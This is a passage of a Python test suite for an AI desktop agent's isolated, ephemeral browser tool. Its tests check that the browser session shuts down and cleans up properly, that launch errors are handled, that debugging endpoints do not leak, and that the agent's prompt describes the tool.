        assert "ws://" not in blob and "DevToolsActivePort" not in blob

    asyncio.run(go())


def test_desktop_browser_closes_on_engine_shutdown_and_host_close(fake_session_factory):
    host, engine = _host(mode="drive", gate=_fake_gate(live=True))

    async def go():
        opened = await host.call(
            "desktop_browser", {"action": "open", "url": "https://example.com/"}, "o"
        )
        assert not opened["isError"]
        session = fake_session_factory[0]
        engine._shutdown_requested = True
        stopped = await host.call("desktop_browser", {"action": "status"}, "st")
        assert stopped["isError"] and "Task was stopped" in stopped["text"]
        assert session.closed >= 1 and session.running is False
        assert host._browser is None

        engine._shutdown_requested = False
        again = await host.call(
            "desktop_browser", {"action": "open", "url": "https://example.com/"}, "o2"
        )
        assert not again["isError"]
        second = fake_session_factory[1]
        await host.close_browser()
        assert second.closed == 1 and host._browser is None

    asyncio.run(go())


def test_desktop_browser_open_launch_error_keeps_host_clean(monkeypatch):
    class _Broken(_FakeSession):
        def open(self, url=None, *, include_image=True):
            self.running = False
            raise BrowserError("Could not launch the isolated browser.")

    monkeypatch.setattr(pi_tools, "_new_browser_session", lambda: _Broken())
    host, _ = _host(mode="drive", gate=_fake_gate(live=True))
    res = asyncio.run(
        host.call(
            "desktop_browser", {"action": "open", "url": "https://example.com/"}, "o"
        )
    )
    assert res["isError"] and "Could not launch" in res["text"]
    assert host._browser is None
    assert host.mutated is True


# ---------------------------------------------------------------- prompt / schema wiring
def test_prompt_and_bridge_describe_isolated_browser_and_preserve_rules():
    harness = pi_harness.PiHarness(
        SimpleNamespace(started=True),
        engine=SimpleNamespace(
            _pointer_frame=lambda frame: None,
            _recent_tasks=[],
        ),
        host=SimpleNamespace(),
        model="muse-ember-1.1",
        effort="low",
        mode="drive",
    )
    drive_prompt = harness._compose_prompt("Find the docs page", None)
    assert "desktop_browser" in drive_prompt
    assert "isolated ephemeral" in drive_prompt
    assert "signed-in browser" in drive_prompt
    assert "desktop_controller" in drive_prompt
    assert "desktop_sequence" in drive_prompt
    guide = pi_harness.PiHarness(
        SimpleNamespace(started=True),
        engine=SimpleNamespace(_pointer_frame=lambda frame: None, _recent_tasks=[]),
        host=SimpleNamespace(),
        model="muse-ember-1.1",
        effort="low",
        mode="guide",
    )
    guide_prompt = guide._compose_prompt("How do I open a tab?", None)
    assert "desktop_browser" not in guide_prompt

    source = BRIDGE.read_text(encoding="utf-8")
    assert 'name: "desktop_browser"' in source
    assert 'desktop_browser: "Use isolated browser"' in source
    assert "desktop_browser" in source
    assert "isolated ephemeral Chrome/Edge" in source
    assert "re-observe when a ref is stale" in source
    # Existing prompt/tool content is preserved.
    assert "desktop_controller" in source
    assert "desktop_sequence" in source
    assert "Use desktop_hover" in source
    assert "confirmed once" in source


def test_pi_harness_closes_host_browser_when_run_ends():
    from airdrive.core.types import DisplayGeometry, Frame

    display = DisplayGeometry(0, 0.0, 0.0, 1280.0, 720.0, 1.0)
    closed = {"count": 0}

    class _Engine:
        _shutdown_requested = False
        _recent_tasks: list = []

        async def _fresh_frame(self, timeout=1.0):
            return Frame(_jpeg(), 1280, 720, 0.0, 1, display)

        def _pointer_frame(self, frame):
            return (0, 0)

    class _Host:
        tool_calls = 0
        last_summary = ""

        async def call(self, name, args, tool_call_id=""):
            return {"text": "ok", "details": {}, "isError": False}

        async def close_browser(self):
            closed["count"] += 1

    class _Service:
        started = True

        async def start_prompt(self, *, text, images, model, effort, event_callback, tool_handler):
            fut = asyncio.get_running_loop().create_future()
            fut.set_result({"ok": True, "text": "Done."})
            return fut

        async def abort(self, timeout=4.0):
            return None

        def set_handlers(self, **kwargs):
            return None

    harness = pi_harness.PiHarness(
        _Service(),
        engine=_Engine(),
        host=_Host(),
        model="muse-ember-1.1",
        effort="low",
        mode="drive",
        max_seconds=5.0,
    )
    res = asyncio.run(harness.run("Do the task"))
    assert res.status == "done"
    assert closed["count"] == 1
